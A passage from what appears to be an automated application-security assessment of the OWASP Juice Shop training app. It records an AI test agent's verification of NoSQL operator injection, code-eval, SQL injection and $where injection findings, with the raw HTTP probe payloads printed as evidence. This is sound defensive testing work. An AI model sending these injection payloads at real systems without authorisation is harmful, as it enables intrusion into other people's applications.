- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   PATCH /rest/products/reviews
Responses  crafted 500 · 200

the agent said: "id accepts a NoSQL operator object like $ne causing the filter to match multiple reviews instead of one, allowing bulk overwrite."
```

</details>

Cross-run key `routes/updateproductreviews.ts|CWE-943` · files: `evidence/T-062-f8293d146db101eb-exchanges.json`, `evidence/T-062-f8293d146db101eb-poc.har`, `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-1.png`, `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-http-3.png`, `evidence/T-062-f8293d146db101eb-review-update-lacks-ownership-check-explanation-1.png` · [test details](#details-t-062)

<a id="t-081"></a>
#### 🟨 T-081 · NoSQL operator injection — routes/likeProductReviews.ts:25

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟡 Medium, unchanged | CWE-943 · injection | clear | 2026-12-21 06:21 UTC | [F-081](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-081) |

**Why not confirmed:** No proof: the test ran, but the controls stopped at step 12, where control 'baseline #1' got no answer.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `GET /rest/products/1/reviews` | account-1 | 200, 369 bytes |
| **5** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **6** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |
| **7** | `POST /rest/products/reviews` | account-1 | 400, 24 bytes |
| **8** | `POST /rest/products/reviews` | account-1 | 404, 21 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-081-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Step 5** · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦(vrf93f0efcaeec0bd3d⟧"}}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"Wrong Params"}
```

**Step 6** · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦vrf93f0efcaeec0bd3d⟧"}}

HTTP/1.1 404 Not Found
content-type: application/json; charset=utf-8

{"error":"Not found"}
```

**Step 7** · `POST /rest/products/reviews` as account-1 → 400, 24 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦(vrf93f0efcaeec0bd3d⟧"}}

HTTP/1.1 400 Bad Request
content-type: application/json; charset=utf-8

{"error":"Wrong Params"}
```

**Step 8** · `POST /rest/products/reviews` as account-1 → 404, 21 bytes

```text
engine error: no
```

```http
POST /rest/products/reviews HTTP/1.1
authorization: [identity account-1]
content-type: application/json

{"id":{"$regex":"⟦vrf93f0efcaeec0bd3d⟧"}}

HTTP/1.1 404 Not Found
content-type: application/json; charset=utf-8

{"error":"Not found"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/reviews` as code.
- **Test** — Recorded 5 HTTP responses, including responses to syntax-breaking and balanced inputs. Request entries without a recorded response: 1.
- **Result** — the controls stopped at step 12, where control 'baseline #1' got no answer.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the controls stopped at step 12, where control 'baseline #1' got no answer.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/products/reviews
Responses  crafted 400 · 404

the agent said: "id is used unchanged in findOne/update filters; sending {"$ne":-1} should match an existing review and return success (no error), while a nonexistent id like -1 returns the literal 'Not found' error."

experiment check: the controls stopped at step 12, where control 'baseline #1' got no answer
```

</details>

Cross-run key `routes/likeproductreviews.ts|CWE-943` · files: `evidence/T-081-poc.har`, `evidence/T-081-nosql-operator-injection-http-1.png` · [test details](#details-t-081)

### Code injection

<a id="t-049"></a>
#### 🟥 T-049 · B2B order body evaluated by notevil in vm — routes/b2bOrder.ts:23

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 Verified without exploit, medium confidence | 🟠 High, unchanged | CWE-94 · injection | clear | 2026-12-21 06:27 UTC | [F-049](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-049) |

**What the test showed:** Code injection through orderLinesData, because only names no code can know make the backend fail when sent in orderLinesData.

- ✓ **Why this proves it:** Only the fresh names, which no code can know, raised an error; names the language always knows did not, and an input that is only looked up treats all of them alike. So the backend evaluates the input as code. No exploit ran, so this shows the weakness without confirming it.
- ✓ **All steps:** known name 'undefined', steps 24, 28: evaluated without error; known name 'Number', steps 26, 30: evaluated without error; unknown name, steps 23, 25, 27, 29: evaluation failed.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 2 | `POST /b2b/v2/orders` | account-1 | 200, 106 bytes |
| 5 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 6 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 7 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 8 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 9 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 10 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| 11 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 12 | `POST /b2b/v2/orders` | account-1 | 500, 2980 bytes |
| 13 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 14 | `POST /b2b/v2/orders` | account-1 | 500, 2955 bytes |
| 15 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 16 | `POST /b2b/v2/orders` | account-1 | 500, 2699 bytes |
| 17 | `POST /b2b/v2/orders` | account-1 | 500, 2987 bytes |
| 18 | `POST /b2b/v2/orders` | account-1 | 500, 2993 bytes |
| … | 10 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-1.png](evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-1.png)

![Evidence image evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-2.png](evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-049-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: POST /b2b/v2/orders evaluates body.orderLinesData as JavaScript inside a node vm (notevil). Sending an expression referencing an unknown random identifier reliably errors (500, notevil stack trace), while the same expression referencing a known in-scope identifier (undefined, Number) reliably succeeds (200), across two repeats with two different identifier pairs. This proves code evaluation of th…
```

**Attack · step 23** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Unknown identifier #1 in orderLinesData causes server error
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd3ba5890","orderLinesData":"1+(vrf37c9aae75c)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Normal request · step 24** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Known identifier (undefined) in same position succeeds
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd3ba5890","orderLinesData":"1+(undefined)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfd3ba5890","orderNo":"554c1505f65bf56e05477249bb61f11f","paymentDue":"2027-01-04T06:26:43.133Z"}
```

**Control · step 25** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Unknown identifier #2 (different name) also errors
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd3ba5890","orderLinesData":"1+(vrf67fbd9e62d)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 26** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Known identifier (Number) succeeds
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd3ba5890","orderLinesData":"1+(Number)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfd3ba5890","orderNo":"554c1505f65bf56e05477249bb61f11f","paymentDue":"2027-01-04T06:26:43.534Z"}
```

**Control · step 27** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Repeat: unknown identifier #1 errors again
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd3ba5890","orderLinesData":"1+(vrf37c9aae75c)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 28** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Repeat: known identifier (undefined) succeeds again
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd3ba5890","orderLinesData":"1+(undefined)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfd3ba5890","orderNo":"554c1505f65bf56e05477249bb61f11f","paymentDue":"2027-01-04T06:26:43.933Z"}
```

**Control · step 29** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Repeat: unknown identifier #2 errors again
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd3ba5890","orderLinesData":"1+(vrf67fbd9e62d)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 30** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Repeat: known identifier (Number) succeeds again
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrfd3ba5890","orderLinesData":"1+(Number)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrfd3ba5890","orderNo":"dafddd110088cbf2bb9cf00ac8663119","paymentDue":"2027-01-04T06:26:44.334Z"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/b2b/v2/orders` as code.
- **Test** — Recorded 25 HTTP responses, including responses to syntax-breaking and balanced inputs, unknown and known names.
- **Result** — Fresh unknown names in the declared input raised an evaluation error that names the language knows did not.
- **Verdict** — 🟠 **Verified without exploit.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /b2b/v2/orders
Responses  crafted 500 · 200

the agent said: "If orderLinesData is evaluated server-side as code, referencing a known in-scope identifier succeeds (200) while an unknown identifier throws ReferenceError (500/err), proving code evaluation without a returned result."
```

</details>

Cross-run key `routes/b2border.ts|code-eval` · files: `evidence/T-049-exchanges.json`, `evidence/T-049-poc.har`, `evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-1.png`, `evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-2.png` · [test details](#details-t-049)

<a id="t-008"></a>
#### 🟨 T-008 · Server-side eval of user profile username — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🔴 Critical, unchanged | CWE-95 · injection | clear | 2026-12-21 06:23 UTC | [F-008](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-008) |

**Why not confirmed:** No proof: the test ran, but the controls stopped at step 5, where control 'baseline #1' was redirected (HTTP 302) and did not reach the handler.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `POST /profile` | account-1 | 302, 30 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-008-5117ad971d4ab2ce-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Only a baseline POST /profile with a non-injected username was observed (redirect to /profile); the server never returned a page showing whether a #{...} expression was evaluated, so server-side eval via the username field remains unproven in this run.
```

**Normal request · step 5** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline profile update with plain marker username, no injection attempted
```

```http
POST /profile HTTP/1.1

username=vrf87b2e03e_plain

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 1 HTTP response. Request entries without a recorded response: 1.
- **Result** — the controls stopped at step 5, where control 'baseline #1' was redirected (HTTP 302) and did not reach the handler.
- **Verdict** — 🟡 **Undecided.** No proof: the test ran, but the controls stopped at step 5, where control 'baseline #1' was redirected (HTTP 302) and did not reach the handler.

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B

the agent said: "Username field set to #{...} is eval()'d server-side; a harmless arithmetic expression should be evaluated and reflected in the rendered profile page, proving code execution."

experiment check: the controls stopped at step 5, where control 'baseline #1' was redirected (HTTP 302) and did not reach the handler
```

</details>

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-008-5117ad971d4ab2ce-poc.har`, `evidence/T-008-5117ad971d4ab2ce-server-side-eval-of-user-profile-username-http-1.png` · [test details](#details-t-008)

<a id="t-050"></a>
#### 🟨 T-050 · Stored username evaluated with eval in profile page — routes/userProfile.ts:65

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-94 · injection | clear | 2026-12-21 06:25 UTC | [F-050](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-050) |

**Why not confirmed:** Agent's assessment: Source confirms routes/userProfile.ts:65 evaluates eval() on a stored username matching #{...}, with no sanitization.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**Requests** (bold: the steps the verdict rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **4** | `GET /profile` | account-1 | 200, 5124 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-050-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record.

```text
Test agent's account: Source confirms a stored username matching #{code} is passed to eval() at GET /profile (routes/userProfile.ts:65), but exploitation requires first setting the username to a #{...} payload via POST /profile. That write request is outside the finding's declared/evidenced routes and was refused by the verification tooling, so no injection was actually sent; the only recorded request (GET /profile) s…
```

**Normal request · step 4** · `GET /profile` as account-1 → 200, 5124 bytes

```text
Test agent: Authenticated GET /profile returns normal profile page without any injected #{...} username
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title>
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input as code.
- **Test** — Recorded 1 HTTP response.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: Source confirms routes/userProfile.ts:65 evaluates eval() on a stored username matching #{...}, with no sanitization.

Cross-run key `routes/userprofile.ts|code-eval` · files: `evidence/T-050-poc.har`, `evidence/T-050-stored-username-evaluated-with-eval-in-profile-page-http-1.png` · [test details](#details-t-050)

### SQL injection

<a id="t-006"></a>
#### 🟥 T-006 · SQL injection in login authentication query — routes/login.ts:34

**Verified** · confidence medium · 🔴 Critical, unchanged

**What the test showed:** A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.

**Limits:** 1 of 2 variants tested. Result based on variant variant-001. Only the cited requests are covered. Further effects such as a login bypass require separate proof.

[test details](#details-t-006)

##### 🟥 Variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-21 06:28 UTC | [F-006](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-006) |

**What the test showed:** SQL injection through email, because only a syntax break in email makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 4, 10: no engine error; balanced '"', steps 6, 12: no engine error; balanced '`', steps 8, 14: no engine error; syntax break "'", steps 3, 9: engine error; syntax break '"', steps 5, 11: no engine error; syntax break '`', steps 7, 13: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** cited requests only
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **3** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **4** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **5** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **6** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **7** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **8** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **9** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **10** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **11** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **12** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **13** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **14** | `POST /rest/user/login` | anonymous | 401, 26 bytes |

##### Evidence images

![Evidence image evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-1.png](evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-1.png)

![Evidence image evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-2.png](evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-006-9195e456f4b3ceee-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. It left out the excerpt of step 3, whose answer is withheld or not kept; the excerpt of step 4, whose answer is withheld or not kept; the excerpt of step 9, whose answer is withheld or not kept; the excerpt of step 10, whose answer is withheld or not kept; the excerpt of step 5, whose answer is withheld or not kept; the excerpt of step 7, whose answer is withheld or not kept; mark 1, which is not in the answer shown of step 3; mark 2, which is not in the answer shown of step 4. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 6, 8, 11, 12, 13, 14.

```text
Test agent's account: Sending an unescaped single quote in the login email field breaks the raw SQL query (HTTP 500, engine error), while sending the balanced/escaped equivalent restores normal behavior (HTTP 401, no engine error). This proves attacker-controlled email text reaches the SQL literal unsanitized, the root cause enabling authentication bypass via SQL injection.
```

**Attack · step 3** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Email ending in a single quote breaks the SQL string literal
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf18d495a9@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 4** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Balanced double single-quote restores valid SQL syntax
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf18d495a9@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Attack · step 9** · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
Test agent: Repeat of the single-quote break control
Verifier's observation: engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf18d495a9@example.com'"}

HTTP/1.1 500 Internal Server Error

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 10** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Repeat of the balanced control
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf18d495a9@example.com''"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 5** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Double-quote character does not break the query
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf18d495a9@example.com\""}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 7** · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
Test agent: Backtick character does not break the query
Verifier's observation: no engine error
```

```http
POST /rest/user/login HTTP/1.1

{"password":"[credential withheld]","email":"nonexistent_vrf18d495a9@example.com`"}

HTTP/1.1 401 Unauthorized

[answer withheld from models; kept for the operator in the HAR file]
```

**Control · step 6** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf18d495a9@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 8** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf18d495a9@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 12** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf18d495a9@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 14** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf18d495a9@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 11** (syntax break '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf18d495a9@example.com\⟧"⟦"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 13** (syntax break '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦nonexistent_vrf18d495a9@example.com`⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/user/login` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /rest/user/login
Responses  crafted 500 · 401

the agent said: "Testing whether control characters break the raw SQL query built from the email field."
```

</details>

Cross-run key `routes/login.ts|CWE-89` · files: `evidence/T-006-9195e456f4b3ceee-exchanges.json`, `evidence/T-006-9195e456f4b3ceee-poc.har`, `evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-1.png`, `evidence/T-006-9195e456f4b3ceee-sql-injection-in-login-authentication-query-http-2.png`

##### ▫ Variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-006](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-006) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/login.ts|CWE-89`

### Template injection

<a id="t-035"></a>
#### 🟨 T-035 · Input compiled as template source — routes/userProfile.ts:90

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟨 **Undecided**, low confidence | 🟠 High, unchanged | CWE-1336 · injection | clear | 2026-12-21 06:29 UTC | [F-035](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-035) |

**Why not confirmed:** Agent's assessment: The finding's evidenced sink (routes/userProfile.ts:90, eval of username matching #{...}) is only reachable via GET /profile, which is the sole route resolved for this finding.

- **Limits:** The evidence does not establish a conclusive result for this finding.

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input as code.
- **Test** — No HTTP request was recorded for this test.
- **Result** — No conclusive result was recorded.
- **Verdict** — 🟡 **Undecided.** Agent's assessment: The finding's evidenced sink (routes/userProfile.ts:90, eval of username matching #{...}) is only reachable via GET /profile, which is the sole route resolved for this finding.

Cross-run key `routes/userprofile.ts|CWE-1336` · [test details](#details-t-035)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-033"></a>
<details>
<summary>T-033 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/:id/reviews
  hypothesis: The id param is concatenated unsanitized into a $where expression; a true predicate returns all reviews
    while a false predicate returns none, proving injection beyond numeric casting.
- step: 11
  path: /rest/products/:id/reviews
  hypothesis: The id param is concatenated into a $where JS expression; injecting a boolean predicate via && changes
    result set between true and false conditions, proving code injection into the $where clause.
```

**Test agent's explanation** (not proof)

```text
The id path parameter is concatenated unsanitized into a MongoDB $where JavaScript expression at routes/showProductReviews.ts:36. Boolean predicate controls (true/false pairs, repeated twice, with two independent complementary predicate forms) consistently split responses into two stable classes: true predicates return the full review set (length 395) matching baseline, false predicates return an empty result (length 30). This behavioral difference proves the injected JS expression is evaluated by the database, confirming $where injection.
```

**Other observations** (not verified)

```text
Only a 40-character truncation guards the id parameter in the challenge-enabled branch; no sanitization of JS syntax occurs.
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-033 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-033: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-034"></a>
<details>
<summary>T-034: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 5
  path: /rest/track-order/:id
  hypothesis: The id path param is concatenated unsanitized into a MongoDB $where JS predicate, allowing injection
    of arbitrary boolean predicates that change whether any order is returned.
- step: 19
  path: /rest/track-order/:id
  hypothesis: Using a real order id as anchor, injected boolean predicates in the $where clause change whether the
    matching order is returned, proving predicate injection.
```

**Test agent's explanation** (not proof)

```text
The track-order route builds a MongoDB $where predicate by concatenating the path id. Using a real order id as anchor, injecting a true boolean predicate (840240===840240) returned the order (document present, _id field returned), while the complementary false predicate (840240===845300) suppressed it, with the split reproduced across two independent true/false pairs and repeated twice each. This confirms server-side JavaScript predicate injection into the $where clause.
```

**Other observations** (not verified)

```text
Reviews route /rest/products/:id/reviews was not tested; finding scoped to track-order was sufficient to confirm the class.
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

not-reviewed. 1 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
The follow-up QA asked for produced a checked proof, which is not reviewed (VER-046).
QA interpretation from review 1. Step 6 (observed). Baseline nonexistent orderId returns a 67-byte echo fallback, establishing the no-match response shape.
QA interpretation from review 1. Step 7 (open). True predicate (686038===686038) returned identical length/shape to the false predicate (step 8), both echoing the injected id rather than revealing a genuine query-driven difference, because no real orderId anchor existed to make the leading equality clause true.
```

#### Evidence review

